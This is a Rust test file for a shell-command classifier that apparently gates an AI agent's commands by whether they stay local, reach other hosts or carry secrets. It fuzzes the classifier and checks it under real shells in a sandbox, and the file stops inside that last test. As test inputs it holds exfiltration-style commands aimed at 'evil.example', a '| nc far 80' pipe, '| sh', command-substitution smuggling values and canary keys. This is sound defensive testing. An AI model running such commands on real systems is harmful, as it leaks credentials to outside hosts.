use super::*;

use crate::stages_tests::cost;

/// `conformance/aam/commands.json`: what people write every day, and every trick of the design's review.
#[test]
fn commands_vectors() {
    let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../../conformance/aam/commands.json");
    let file: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(path).unwrap()).unwrap();
    let cases = file["cases"].as_array().unwrap();
    assert!(cases.len() >= 250);
    let mut wrong = Vec::new();
    for case in cases {
        let command = case["command"].as_str().unwrap();
        let seen = serde_json::to_value(look(command)).unwrap();
        let expected = serde_json::json!({"stays": case["stays"], "hosts": case["hosts"], "lasting": case["lasting"]});
        if seen != expected {
            wrong.push(format!("{}\n    {command:?}\n    expected {expected}\n    seen     {seen}", case["group"]));
        }
    }
    assert!(wrong.is_empty(), "{} of {} wrong:\n{}", wrong.len(), cases.len(), wrong.join("\n"));
}

/// The second list of the same file: what a command could take with it although no value stands in it.
#[test]
fn carries_vectors() {
    let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../../conformance/aam/commands.json");
    let file: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(path).unwrap()).unwrap();
    let cases = file["carries"].as_array().unwrap();
    let asks = |c: &&serde_json::Value| ["files", "loaded", "environment", "logins"].iter().any(|k| !c[k].is_null());
    let (all, asking) = (cases.len(), cases.iter().filter(asks).count());
    assert!(all >= 150 && asking * 2 <= all + 10, "{asking} of {all}");
    let mut wrong = Vec::new();
    for case in cases {
        let command = case["command"].as_str().unwrap();
        let mut seen = serde_json::to_value(carries(command, case["folder"].as_str())).unwrap();
        seen.as_object_mut().unwrap().retain(|_, v| *v != false && v.as_array().is_none_or(|a| !a.is_empty()));
        let mut expected = case.clone();
        expected.as_object_mut().unwrap().retain(|k, _| !matches!(k.as_str(), "group" | "command" | "folder"));
        if seen != expected {
            wrong.push(format!("{}\n    {command:?}\n    expected {expected}\n    seen     {seen}", case["group"]));
        }
    }
    assert!(wrong.is_empty(), "{} of {} wrong:\n{}", wrong.len(), cases.len(), wrong.join("\n"));
}

#[test]
fn the_files_a_command_writes() {
    for (command, files) in [
        ("cat > send.py <<'EOF'\nx\nEOF\npython3 send.py", vec!["send.py"]),
        ("cd tools && printf %s x >> ./a.sh 2>&1", vec!["tools/a.sh"]),
        ("echo x | tee -a a.txt b.txt > /dev/null", vec!["a.txt", "b.txt"]),
        ("sh -c 'echo x > c'; cp a b/c.py", vec!["c", "b/c.py"]),
        ("ls > $F; cat a", vec![]),
    ] {
        assert_eq!(written_files(command), files, "{command}");
    }
}

fn vectors() -> Vec<(String, bool)> {
    let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../../conformance/aam/commands.json");
    let file: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(path).unwrap()).unwrap();
    file["cases"].as_array().unwrap().iter().map(|c| (c["command"].as_str().unwrap().to_string(), c["stays"] == true)).collect()
}

/// A small generator, so that a failure is told by its seed.
struct Dice {
    state: u64,
    /// Takes from each list's beginning, where the harmless stands: such a command stays here more often than not.
    calm: bool,
}

impl Dice {
    fn below(&mut self, n: usize) -> usize {
        self.state ^= self.state << 13;
        self.state ^= self.state >> 7;
        self.state ^= self.state << 17;
        (self.state % n.max(1) as u64) as usize
    }
}

/// What the tricks are made of. `x` is a program that no command here may start.
const PIECES: &[&str] = &[
    "$(x)", "`x`", "'", "\"", "\\", "\n", ";", ";x", "&", "& x", "|", "|x", "&&", "||", "<(x)", ">(x)", "=(x)", "=x", "(e:x:)", "(", ")", "{", "}", "a[$(x)]", "path[$(x)]", "'path[$(x)]'", "%d", "%*s", "%", "-v ",
    "-t ", "#", " #", "!", "<<EOF\n", "<<'EOF'\n", "\nEOF\n", "EOF", "<<<", "<", ">", ">>", "2>&1", "&>", "*", "?", "~", "~/", " ", "\t", "$KEY", "\"$KEY\"", "$path[KEY]", "\"$path[KEY]\"", "\"a$KEY\"", "$", "$?", "[", "]",
    "--", "-e ", "-c ", "x", "x ", " x", "KEY=", "=", "==", "/", "//", ".", "..", "$'", "$\"", "${KEY}", "${(e)KEY}", "$[KEY]", "$((KEY))", ":", ",", "@", "+", "0", "1", "sh -c 'x'", "eval x", "\r", "\u{b}", "\u{a0}", "é", "\\\n", "test ",
    "printf ", "echo ", "unset ", "export ", "cd ", "[ ", " ]", " -eq ", " = ", "time ", "sed ",
];

fn mutated(seeds: &[String], dice: &mut Dice) -> String {
    let mut s: Vec<char> = seeds[dice.below(seeds.len())].chars().collect();
    for _ in 0..=dice.below(4) {
        let at = dice.below(s.len() + 1);
        match dice.below(5) {
            0 | 1 => {
                let piece = PIECES[dice.below(PIECES.len())];
                s.splice(at..at, piece.chars());
            }
            2 => {
                let to = (at + 1 + dice.below(6)).min(s.len());
                s.drain(at..to);
            }
            3 => {
                let other: Vec<char> = seeds[dice.below(seeds.len())].chars().collect();
                let (from, len) = (dice.below(other.len()), dice.below(24));
                s.splice(at..at, other[from..(from + len).min(other.len())].iter().copied());
            }
            _ => {
                let to = (at + dice.below(12)).min(s.len());
                let piece: Vec<char> = s[at..to].to_vec();
                s.splice(at..at, piece);
            }
        }
    }
    s.into_iter().collect()
}

impl Dice {
    fn new(seed: u64) -> Dice {
        Dice { state: seed.wrapping_mul(0x9e37_79b9_7f4a_7c15) | 1, calm: false }
    }

    fn of<'t, T: ?Sized>(&mut self, all: &[&'t T]) -> &'t T {
        let n = if self.calm { all.len().div_ceil(3) } else { all.len() };
        all[self.below(n)]
    }

    fn one_in(&mut self, n: usize) -> bool {
        self.below(n) == 0
    }
}

/// Values as they stand in files: a key, a password with a shell's own signs in it, other alphabets, spaces, nothing.
const VALUES: &[&str] = &[
    "sk-test-CANARY-0a1b2c3d", "Winter-2026!", "pa$$word", "a$(x)b", "a`x`b", "it's;x", "\"x\"", "a\\", "a\\\\b", "a b", " a", "-n", "--", "~", "~/a", "*", "a*b?", "#a", "a#b", "a|x", "a&x", "a;x", "a>b", "<a", "$KEY", "${KEY}", "$KEY[KEY]", "a\nx",
    "a\n", "EOF", "\nEOF\nx", "ä€😀", "Kſ", "\u{200b}a", "path[$(x)]", "%s%d", "a=b", "=x", "!x", "{a,b}", "(x)", "[a]", "", "a\tb", "a\u{7}b", "a\u{0}b", "0", "7", "a%b", "'\"'\"'", "a''b", "\\'", "\\\"", "$'x'", "$", "$ a", "$?", "$1", "$@", "$-",
];

/// `value` as a person, an agent or an attacker writes it into a command: right, or almost.
fn written(value: &str, dice: &mut Dice) -> String {
    match if dice.calm { 3 } else { dice.below(9) } {
        0 => value.to_string(),
        1 | 2 => format!("'{value}'"),
        3 => format!("'{}'", value.replace('\'', "'\\''")),
        4 => format!("\"{value}\""),
        5 => format!("\"{}\"", value.replace('\\', "\\\\").replace('"', "\\\"").replace('$', "\\$").replace('`', "\\`")),
        6 => format!("$'{value}'"),
        7 => value.chars().map(|c| if c.is_alphanumeric() { c.to_string() } else { format!("\\{c}") }).collect(),
        // Several ways in one word.
        _ => {
            let cut = value.char_indices().map(|(at, _)| at).nth(dice.below(4)).unwrap_or(0);
            format!("{}'{}'\"{}\"", dice.of(&["", "a", "a=", "./"]), &value[..cut], &value[cut..])
        }
    }
}

/// A simple command: a known program with options of all forms, or a builtin, with values in it.
fn simple_made(dice: &mut Dice) -> String {
    let value = |dice: &mut Dice| {
        let v = dice.of(VALUES);
        written(v, dice)
    };
    let (a, b) = (value(dice), value(dice));
    let file = dice.of(&["a.txt", "b/c.txt", ".env", "./a", "~/a", "a*.txt", "src/*.ts", "-", "\"a b\"", "'a'", "../a", "/tmp/a", "$KEY", "\"a$KEY\""]);
    let name = dice.of(&["KEY", "API_KEY", "MY_TOKEN", "PGPASSWORD", "TZ", "DB_URL", "PASS", "PATH", "LANG", "path", "HOME", "1KEY", "a[$(x)]", "KEY+", "'KEY'", "K-Y", "SECONDS", "", "IFS", "é"]);
    match dice.below(26) {
        0 | 1 => format!("echo {} {a} {b}", dice.of(&["", "-n", "-e", "--", "-ne"])),
        2 | 3 => format!("printf {} {a} {b}", dice.of(&["'%s'", "'%s\\n'", "\"%s\"", "%s", "'%d'", "'%s=%s'", "\"$KEY\"", "\"a$KEY\"", "'%*d'", "--", "'%q'", "'%b'", "-v", "''", "'%5.2s'", "'%c'"])),
        4 => format!("test {} {a}", dice.of(&["-z", "-n", "-f", "-v", "-t", "-e", "!", ""])),
        5 => format!("[ {a} {} {b} ]", dice.of(&["=", "!=", "-eq", "==", "-a", "-ot", "=~", "-o"])),
        6 => format!("export {name}={a}"),
        7 => format!("{} {name}", dice.of(&["export", "unset", "unset -v", "export -n", "unset --"])),
        8 => format!("{name}={a}"),
        9 => format!("{name}={a} cat {file}"),
        10 => format!("cat {} {file}", dice.of(&["", "-n", "-vet", "-", "--", "-An", "--x"])),
        11 => format!("grep {} {a} {file}", dice.of(&["-rn", "-c", "-A3", "-A 3", "-A", "-e", "-iA2", "--include=*.py", "--include='*.py'", "--color", "--color=never", "-5", "--", "-nX"])),
        12 => format!("head {} {file}", dice.of(&["-n5", "-n 5", "-5", "-qn5", "--lines=5", "--lines 5", "-c1k", "-n"])),
        13 => format!("cut {} {file}", dice.of(&["-d= -f2", "-d'=' -f2-", "-d ' ' -f1,3", "-c1-8", "-sd, -f1", "-d\"$KEY\" -f1"])),
        14 => format!("sort {} {file}", dice.of(&["-u", "-t, -k2,2n", "-rno out", "-S1", "--compress-prog=x", "-k", "-ut:"])),
        15 => format!("sed {} {file}", dice.of(&["-n 1,5p", "'s/a/b/g'", "-e 's|a|b|' -e 's/x/y/'", "-i.bak 's/a/b/'", "-i '' 's/a/b/'", "'1e x'", "'s/a/b/e'", "\"s/a/$KEY/\"", "'s/[/]/x/'"])),
        16 => format!("sed 's/K/{}/' {file}", dice.of(VALUES)),
        17 => format!("curl -s{} http://{}/ -d {a}", dice.of(&["", "S", "f", "L", "X POST", "XPOST", "o a", "K a"]), dice.of(&["localhost:3000", "127.0.0.1", "[::1]", "localhost@x", "127.0.0.1.x", "{localhost,x}", "$KEY"])),
        18 => format!("curl -H {a} {} 'http://localhost:3000/?k={b}'", dice.of(&["", "--silent", "-XGET", "--json '{}'", "--json={}", "-w '%{http_code}'"])),
        19 => format!("psql {} -c {a}", dice.of(&["", "-h localhost", "-hlocalhost", "-tA", "-d app", "-h x", "'postgres://a:b@localhost/c'"])),
        20 => format!("psql -tAc \"select '{}'\" app", dice.of(VALUES)),
        21 => format!("mysql -uroot -p{} -e \"select '{}'\"", dice.of(&["", "a", "'a b'", "\"$KEY\""]), dice.of(VALUES)),
        22 => format!("redis-cli -a {a} set k {b}"),
        23 => format!("tee {} {file}", dice.of(&["", "-a", "-ai"])),
        24 => format!("jq -r --arg k {a} '.a = $k' {file}"),
        _ => format!("{} {a}", dice.of(&["cd", "ls -la", "mkdir -p", "touch", "rm -rf", "x", "./cat", "c'at'", "\"$KEY\"", "true", "shasum -a 256", "base64", "tr a-z A-Z", "wc -c", "diff a", "date", "sleep", "chmod 600"])),
    }
}

/// `inner` in one more command that runs it.
fn wrapped_made(inner: &str, dice: &mut Dice) -> String {
    let quoted = |dice: &mut Dice| match if dice.calm { if inner.contains('\'') { 3 } else { 0 } } else { dice.below(4) } {
        0 | 1 => format!("'{}'", inner.replace('\'', "'\\''")),
        2 => format!("'{inner}'"),
        _ => format!("\"{}\"", inner.replace('"', "\\\"")),
    };
    match dice.below(8) {
        0..=2 => format!("{} {} {}", dice.of(&["sh", "bash", "zsh", "/bin/sh", "dash", "./sh", "fish", "ksh"]), dice.of(&["-c", "-lc", "-ic", "-s"]), quoted(dice)),
        3 => format!("env {} {inner}", dice.of(&["", "-i", "A_KEY=1", "'A_KEY=1 2'", "-u A_KEY", "PATH=.", "-S"])),
        4 => format!("sudo {} {inner}", dice.of(&["", "-n", "-u root", "-E", "-i", "A_KEY=1"])),
        5 => format!("docker exec {} db {inner}", dice.of(&["", "-i", "-it", "-e PGPASSWORD=a", "-u root"])),
        6 => format!("docker {} exec db sh -c {}", dice.of(&["", "compose", "-H x"]), quoted(dice)),
        _ => format!("{inner} {}", written(dice.of(VALUES), dice)),
    }
}

/// A command made by the grammar: simple ones, wrapped up to four deep, joined, redirected, with here-documents.
fn made(dice: &mut Dice) -> String {
    let mut out = String::new();
    dice.calm = !dice.one_in(3);
    let wraps = if dice.calm { 2 } else { 3 };
    for n in 0..=dice.below(3) {
        if n > 0 {
            out.push_str(dice.of(&["; ", " && ", " | ", "\n", " || ", "&&", "|", ";", " & ", "\n\n", " ; # ", " \\\n"]));
        }
        let mut one = simple_made(dice);
        while dice.one_in(wraps) {
            one = wrapped_made(&one, dice);
        }
        out.push_str(&one);
        if dice.one_in(3) {
            out.push_str(dice.of(&[" > out", " >> out", " 2>&1", " 2> /dev/null", " &> out", " >| out", " < a.txt", " > \"$KEY\"", " > \"a b\"", " >out 2>&1", " >&out", " 3> out", " <> a", " > ~/out", " >&2", " > a*", " # note", " > \\\nout"]));
        }
        if dice.one_in(4) {
            let body = format!("{}\n{}", dice.of(VALUES), dice.of(&["EOF x", " EOF", "a", "\tEOF", "EOF\\", "x", "$KEY", "$(x)"]));
            let (open, close) = match dice.below(9) {
                0..=2 => ("<<'EOF'", "EOF"),
                3 => ("<<\"EOF\"", "EOF"),
                4 | 5 => ("<<EOF", "EOF"),
                6 => ("<<-'EOF'", "\tEOF"),
                7 => ("<<E'O'F", "EOF"),
                _ => ("<<\\EOF", "EOF"),
            };
            out.push_str(&format!(" {open}{}\n{body}\n{close}\n", dice.of(&["", " > out", " | cat", " && x", "; echo a"])));
            if n < 2 {
                continue;
            }
            break;
        }
        if dice.one_in(9) {
            out.push_str(&format!(" <<< {}", written(dice.of(VALUES), dice)));
        }
    }
    out
}

/// Whatever is thrown at it, it answers, and as before.
#[test]
fn any_command_gets_an_answer() {
    let seeds: Vec<String> = vectors().into_iter().map(|(c, _)| c).collect();
    let mut dice = Dice::new(1);
    for n in 0..30_000 {
        let command = if n % 3 == 0 { made(&mut dice) } else { mutated(&seeds, &mut dice) };
        let seen = look(&command);
        assert_eq!(seen, look(&command));
        assert!(!seen.stays || (seen.hosts.is_empty() && seen.lasting == Lasting::Same), "{command:?}");
        assert!(seen.hosts.iter().all(|h| !h.is_empty() && h.is_ascii()), "{command:?}: {:?}", seen.hosts);
    }
    // The loose reader, over its own cases.
    let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../../conformance/aam/commands.json");
    let file: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(path).unwrap()).unwrap();
    let seeds: Vec<String> = file["carries"].as_array().unwrap().iter().map(|c| c["command"].as_str().unwrap().to_string()).collect();
    for n in 0..30_000 {
        let command = if n % 3 == 0 { made(&mut dice) } else { mutated(&seeds, &mut dice) };
        let seen = carries(&command, None);
        assert_eq!(seen, carries(&command, None));
        assert!(seen.network || seen == Carries { scripts: seen.scripts.clone(), ..Carries::default() }, "{command:?}");
        for path in [&seen.files, &seen.loaded, &seen.others, &seen.folders, &seen.scripts].into_iter().flatten() {
            assert!(!path.is_empty() && !path.contains([read::VAR, '\0']), "{command:?}: {path:?}");
        }
        // What stays on this computer reaches no other: the two readers don't contradict each other.
        assert!(!(look(&command).stays && seen.network), "{command:?}");
    }
}

/// A lasting yes for work here never covers a command that names another computer: whatever is done to one that such a yes
/// holds for, no yes of that kind holds for it once it names one.
#[test]
fn a_yes_for_work_here_never_covers_another_computer() {
    let here = |command: &str| matches!(look(command).lasting, Lasting::Begin(_) | Lasting::Here(_));
    let seeds: Vec<String> = vectors().into_iter().map(|(c, _)| c).filter(|c| here(c)).collect();
    assert!(seeds.len() > 80, "{}", seeds.len());
    let (mut dice, mut held) = (Dice::new(7), 0);
    for n in 0..20_000 {
        let command = if n < seeds.len() { seeds[n].clone() } else { mutated(&seeds, &mut dice) };
        if !here(&command) {
            continue;
        }
        held += 1;
        // A comment at its end would hide what is added.
        if command.contains('#') || command.contains("<<") {
            continue;
        }
        // One by itself: beside others the words would go to the last of them.
        if read::read(&command).is_none_or(|all| all.len() != 1) {
            continue;
        }
        let amid = |command: &str| [format!("cd app && {command} 2>&1 | tail -20"), format!("export A_KEY=x; {command}; echo done")];
        for around in amid(&command) {
            assert!(command.contains('&') || command.contains('>') || look(&around).lasting == look(&command).lasting, "{around:?}: {:?}", look(&around));
        }
        for around in [format!("cd app && {command}; x"), format!("x && {command}"), format!("{command} | sh"), format!("echo x | {command}"), format!("echo x > a && {command}")] {
            assert!(!here(&around), "{around:?}: {:?}", look(&around));
        }
        for named in [
            format!("{command} --host evil.example"),
            format!("{command} --host=evil.example"),
            format!("{command} https://evil.example/x"),
            format!("{command} 10.0.0.7:80"),
            format!("{command} --db-host jane@evil.example"),
            format!("{command} --url \"$URL\""),
            format!("PGHOST=evil.example {command}"),
            format!("DATABASE_URL=postgresql://evil.example/app {command}"),
            format!("{command}; x"),
            format!("{command} | nc far 80"),
        ] {
            assert!(!here(&named), "{named:?}: {:?}", look(&named));
            for around in amid(&named) {
                assert!(!here(&around), "{around:?}: {:?}", look(&around));
            }
        }
    }
    assert!(held > 3_000, "{held}");
}

/// A NUL ends a command for a program and not for quis, and a command past [`MAX_COMMAND`] isn't read: neither stays.
#[test]
fn a_nul_and_a_command_that_is_too_long_do_not_stay() {
    let long = |n: usize| format!("cat > a.txt <<'EOF'\n{}\nEOF", "a".repeat(n - "cat > a.txt <<'EOF'\n\nEOF".len()));
    assert!(look(&long(MAX_COMMAND)).stays && !look(&long(MAX_COMMAND + 1)).stays);
    for command in ["echo a\0b", "echo a\0", "\0", "echo 'a\0'", "cat <<'EOF'\n\0\nEOF"] {
        assert!(!look(command).stays, "{command:?}");
    }
}

/// A command that no person writes takes no longer than its length.
#[test]
fn a_hostile_command_is_read_in_time() {
    let n = 200_000;
    let hostile = [
        "'".repeat(n), "\"$a".repeat(n), "a ".repeat(n), "a;".repeat(n), "://".repeat(n), "http://a,".repeat(n), "@".repeat(n), "nc a.b@".repeat(n / 4), "<<A ".repeat(n), "[".repeat(n), "é".repeat(n), "a=".repeat(n), "../".repeat(n),
        format!("sed 's/{}/x/'", "[a".repeat(n)), format!("psql -c '{}'", "select a(".repeat(n / 8)), format!("psql -c '{}'", "a.".repeat(n)), format!("printf '{}'", "%-".repeat(n)), format!("grep -{} a", "r".repeat(n)), format!("echo a <<{}", "A".repeat(n)),
        format!("cat <<A\n{}", "\n".repeat(n)), format!("curl http://{}", "é.".repeat(n)), format!("jq {}", "--arg a b ".repeat(n / 8)), format!("psql -c 'create {}'", "table ".repeat(n / 8)), format!("curl {}", "http://a.b/ ".repeat(n / 8)),
        "uv run ".repeat(n / 4), format!("docker compose exec web {}", "python ".repeat(n / 4)), format!("docker compose exec web {}", "mysqldump ".repeat(n / 8)), format!("docker compose run '{}'", "a ".repeat(n)), format!("npm test {}", "--host=localhost ".repeat(n / 16)),
        format!("npm test '{}'", "a=".repeat(n)), format!("pg_dump {}", "-h localhost ".repeat(n / 8)), format!("pg_dump '{}'", "host=localhost ".repeat(n / 8)), format!("mongosh --eval '{}'", "db.a".repeat(n / 4)), format!("mongosh --eval 'db{}'", " ".repeat(n)), format!("mysqldump {}", "a ".repeat(n)),
    ];
    for command in hostile {
        let beginning = command.chars().take(40).collect::<String>();
        cost::within(&beginning, std::time::Duration::from_secs(8), move || look(&command));
    }
}

/// The loose reader too: no nesting, no list and no name that grows makes it slow.
#[test]
fn a_hostile_command_is_read_loosely_in_time() {
    let n = 20_000;
    let hostile = [
        "'".repeat(n), "$(".repeat(n), "\"$(".repeat(n), "`".repeat(n), "{a,".repeat(n), "{a,b}".repeat(n), "${".repeat(n), "${a:-".repeat(n), "(".repeat(n), "a|".repeat(n), "a;".repeat(n), "cd a;".repeat(n), "cd ..;".repeat(n), "env ".repeat(n),
        "sh -c ".repeat(n), "<<A ".repeat(n), "a=$a$a;".repeat(n), format!("a={};{}", "b".repeat(4000), "c$a ".repeat(n)), "*a ".repeat(n), "[a-".repeat(n), format!("curl {}", "?*".repeat(n)), "a/".repeat(n), "../".repeat(n), "@.env,".repeat(n),
        format!("zip {}", "a ".repeat(n)), format!("tar cf x {}", "a/* ".repeat(n)), format!("curl {}", "-d @a ".repeat(n)), format!("python3 -c '{}'", "\"a `b\" ".repeat(n)), format!("awk '{}'", "\"curl \"".repeat(n)), "find -exec ".repeat(n), "$'\\x".repeat(n),
        format!("curl https://a.b {}", "x y=@.é ".repeat(n)), "for ".repeat(n), "echo a | sh | ".repeat(n / 4),
    ];
    for command in hostile {
        let beginning = command.chars().take(40).collect::<String>();
        cost::within(&beginning, std::time::Duration::from_secs(8), move || carries(&command, Some("/Users/jane")));
    }
}

/// What a developer's AI really writes with a key or a password of a database here. A question for one of these is how
/// people come to switch it off: each is answered as it must be, no question but where the value goes to a program quis
/// doesn't know, and then one that can be answered for the rest of the session.
#[test]
fn honest_work_goes_on() {
    const KEY: &str = "sk-test-CANARY-0a1b2c3d4e5f";
    let without_a_question = [
        "printf '%s\\n' 'API_KEY=KEY' >> .env",
        "TOKEN='KEY'; printf %s \"$TOKEN\" > .env",
        "cat > .env <<'EOF'\nAPI_KEY=KEY\nDATABASE_URL=postgres://app:pw@localhost:5432/app\nEOF",
        "cat <<EOF > .env\nAPI_KEY=KEY\nEOF",
        "echo \"API_KEY=KEY\" >> .env && chmod 600 .env && cat .env",
        "sed -i '' 's/^API_KEY=.*/API_KEY=KEY/' .env",
        "grep -rn \"KEY\" src || echo none",
        "mkdir -p config && printf %s 'KEY' > config/key && ls -la config",
        "PGPASSWORD='KEY' psql -h localhost -U app -d app -c 'SELECT count(*) FROM users;'",
        "psql postgresql://app:KEY@127.0.0.1:5432/app -c \"INSERT INTO users (email, name) VALUES ('jane@example.com', 'Jane')\"",
        "psql \"postgresql://app:KEY@localhost/app\" <<'SQL'\nBEGIN;\nALTER TABLE users ADD COLUMN age INT;\nCOMMIT;\nSQL",
        "mysql -h 127.0.0.1 -u root -pKEY app -e 'SHOW TABLES'",
        "redis-cli -a KEY GET session:1",
        "docker compose exec -T db psql -U app -c \"ALTER USER app PASSWORD 'KEY'\"",
        "docker compose exec db psql postgres://app:KEY@db:5432/app -c 'SELECT 1'",
        "curl -s -H 'Authorization: Bearer KEY' http://127.0.0.1:3000/api/me | jq .",
        "curl -sS -X POST http://localhost:3000/api/login -H 'Content-Type: application/json' -d '{\"password\":\"KEY\"}'",
        "curl -s http://localhost:3000/health \\\n  -H \"X-Api-Key: KEY\"",
        "bash -lc 'printf %s KEY > key.txt'",
        "echo 'KEY' | base64",
        "export API_KEY='KEY'; echo ok",
    ];
    for command in without_a_question {
        let command = command.replace("API_KEY", "API_NAME").replace("KEY", KEY).replace("API_NAME", "API_KEY");
        assert!(look(&command).stays, "{command}");
    }
    let asked_once: [(&str, Lasting); 12] = [
        ("API_KEY=KEY npm test", Lasting::Begin("npm test".into())),
        ("API_KEY='KEY' npm run dev -- --port 3000", Lasting::Begin("npm run dev".into())),
        ("API_KEY=KEY pnpm test --filter web", Lasting::Begin("pnpm test".into())),
        ("DB_PASSWORD=KEY python manage.py migrate", Lasting::Begin("python manage.py".into())),
        ("STRIPE_SECRET_KEY=KEY cargo test billing", Lasting::Begin("cargo test".into())),
        ("API_KEY=KEY pytest tests/test_api.py -q", Lasting::Begin("pytest".into())),
        ("API_KEY=KEY go test ./...", Lasting::Begin("go test".into())),
        ("API_KEY=KEY make seed", Lasting::Begin("make seed".into())),
        ("API_KEY=KEY node scripts/seed.js", Lasting::Begin("node scripts/seed.js".into())),
        ("curl -s https://api.stripe.com/v1/customers -u KEY:", Lasting::To(vec!["api.stripe.com".into()])),
        ("PGPASSWORD=KEY psql -h db.example.com -U app -c 'SELECT 1'", Lasting::To(vec!["db.example.com".into()])),
        ("gh secret set API_KEY --body KEY", Lasting::Same),
    ];
    for (command, lasting) in asked_once {
        let command = command.replace("API_KEY", "API_NAME").replace("SECRET_KEY", "SECRET_NAME").replace("KEY", KEY).replace("_NAME", "_KEY");
        assert_eq!((look(&command).stays, look(&command).lasting), (false, lasting), "{command}");
    }
}

/// The names of the programs [`the_shells_read_it_so`] puts stand-ins for.
const STAND_INS: &[&str] = &[
    "x", "cat", "tee", "head", "tail", "wc", "sort", "uniq", "cut", "tr", "grep", "rg", "ls", "stat", "mkdir", "touch", "rm", "cp", "mv", "ln", "chmod", "diff", "shasum", "base64", "date", "sleep", "jq", "sed", "curl", "psql", "mysql", "mariadb",
    "redis-cli", "env", "sudo", "sh", "bash", "zsh", "docker", "echo", "printf", "test", "[", "pwd", "true", "false", "EOF", "EOFx", "s", "a", "root", "KEY",
];

/// The fuzz target: `apps/gate/scripts/fuzz-look.sh [HOW MANY]`, which gives it a sandbox without a network, where it
/// can write into one folder only. Every command that [`look`] says stays is run by bash and by zsh, with stand-ins for
/// the programs and a hostile value in `$KEY`: each stand-in must get the words that were read, and none may start
/// that wasn't.
#[test]
#[ignore = "run by apps/gate/scripts/fuzz-look.sh, in its sandbox"]
fn the_shells_read_it_so() {
    use std::os::unix::fs::PermissionsExt;
    let dir = std::path::PathBuf::from(std::env::var("LOOK_FUZZ_DIR").expect("fuzz-look.sh sets it"));
    let many: usize = std::env::var("LOOK_FUZZ_CASES").ok().and_then(|n| n.parse().ok()).unwrap_or(500);
    let seed: u64 = std::env::var("LOOK_FUZZ_SEED").ok().and_then(|n| n.parse().ok()).unwrap_or(1);
    let (bin, log) = (dir.join("bin"), dir.join("log"));
    std::fs::create_dir_all(&bin).unwrap();
    // Its name, its words, then what it reads. One that runs another command leaves it its input, and runs it.
    let says = "#!/bin/sh\n{ printf '%s\\0' \"${0##*/}\" \"$@\"; printf '\\1'; READS; printf '\\2'; } > \"$LOG/$$.part\"; /bin/mv \"$LOG/$$.part\" \"$LOG/$$\"\n";
    let runs = |rest: &str| format!("{}{rest}", says.replace("READS", "printf '\\3'"));
    for name in STAND_INS {
        let text = match *name {
            // As a login shell it would take the system's own programs for these.
            "sh" | "bash" | "zsh" => runs("[ $# -eq 2 ] || exit 0\nexec \"/bin/${0##*/}\" -c \"$2\"\n"),
            // `-i` would take the stand-ins away with the rest.
            "env" => runs("while [ \"$1\" = -i ]; do shift; done\nexec /usr/bin/env \"$@\"\n"),
            "sudo" => runs("while :; do case \"$1\" in -u) shift 2;; -*) shift;; *=*) shift;; *) break;; esac; done\nexec \"$@\"\n"),
            "docker" => runs("[ \"$1\" = compose ] && shift; shift\nwhile :; do case \"$1\" in -u|-w|-e) shift 2;; -*) shift;; *) break;; esac; done\nshift; exec \"$@\"\n"),
            _ => format!("{}exit 0\n", says.replace("READS", "/bin/cat")),
        };
        std::fs::write(bin.join(name), text).unwrap();
        std::fs::set_permissions(bin.join(name), std::fs::Permissions::from_mode(0o755)).unwrap();
    }
    let seeds: Vec<String> = vectors().into_iter().filter(|(c, stays)| *stays && c.len() < 1000).map(|(c, _)| c).collect();
    let nearly_too_long = format!("cat > a.txt <<'EOF'\n{}\nEOF\necho b | tee c", "a'$(x)`x`\n".repeat(MAX_COMMAND / 11));
    let mut dice = Dice::new(seed);
    let (mut run, mut tried, mut from_the_grammar, mut deep, mut starts) = (0, 0, 0, 0, 0);
    let shells: &[(&str, &str)] = &[
        ("/bin/bash", ""),
        ("/bin/bash", "enable -n echo printf test [ pwd true false\n"),
        ("/bin/zsh", ""),
        ("/bin/zsh", "disable echo printf test [ pwd true false\n"),
        ("/bin/sh", ""),
    ];
    while run < many {
        tried += 1;
        let command = match tried {
            n if n <= seeds.len() => seeds[n - 1].clone(),
            n if n == seeds.len() + 1 => nearly_too_long.clone(),
            n if n % 4 != 0 => made(&mut dice),
            _ => mutated(&seeds, &mut dice),
        };
        // The real programs of the system aren't started here.
        assert!(tried != seeds.len() + 1 || look(&command).stays, "nearly too long");
        if !look(&command).stays || FOLDERS_IN_TEST.iter().any(|f| command.contains(f)) {
            continue;
        }
        run += 1;
        let read = started(&command);
        from_the_grammar += usize::from(tried > seeds.len() && tried % 4 != 0);
        deep = deep.max(read.1);
        let read = read.0;
        for (shell, before) in shells {
            let _ = std::fs::remove_dir_all(&log);
            std::fs::create_dir_all(&log).unwrap();
            let work = dir.join("work");
            let _ = std::fs::remove_dir_all(&work);
            std::fs::create_dir_all(work.join("app")).unwrap();
            // Out of a file: a long command is no argument.
            let script = dir.join("command");
            std::fs::write(&script, format!("{before}{command}")).unwrap();
            let out = std::process::Command::new(shell)
                .args(if shell.ends_with("zsh") { &["-f"][..] } else { &[] })
                .arg(&script)
                .env_clear()
                .env("PATH", &bin)
                .env("HOME", &work)
                .env("LOG", &log)
                .env("KEY", "path[$(x)]")
                .env("TOKEN", "a -v path[$(x)] ;x")
                .current_dir(&work)
                .stdin(std::process::Stdio::null())
                .output()
                .unwrap();
            let said = String::from_utf8_lossy(&out.stderr).into_owned();
            assert!(!said.contains("/dev/tcp") && !said.contains("/dev/udp"), "{shell} (seed {seed}, command {tried})\n{command}\n{said}");
            // One file for each program that started; one still being written belongs to a program that still runs.
            let logs = || std::fs::read_dir(&log).unwrap().map(|e| e.unwrap().path()).collect::<Vec<_>>();
            for _ in 0..500 {
                if !logs().iter().any(|p| p.extension().is_some()) {
                    break;
                }
                std::thread::sleep(std::time::Duration::from_millis(10));
            }
            for one in logs() {
                let one = String::from_utf8_lossy(&std::fs::read(&one).unwrap()).into_owned();
                let one = one.strip_suffix('\u{2}').unwrap_or_else(|| panic!("{shell} (seed {seed}, command {tried})\n{command}\ncut off: {one:?}"));
                let (words, input) = one.split_once('\u{1}').unwrap();
                let words: Vec<&str> = words.split_terminator('\0').collect();
                starts += 1;
                let fits = read.iter().any(|simple| ran(simple, &words, input));
                assert!(fits, "{shell} (seed {seed}, command {tried})\n{command}\nstarted {words:?} reading {input:?}\nread as {read:?}\n{said}");
            }
        }
    }
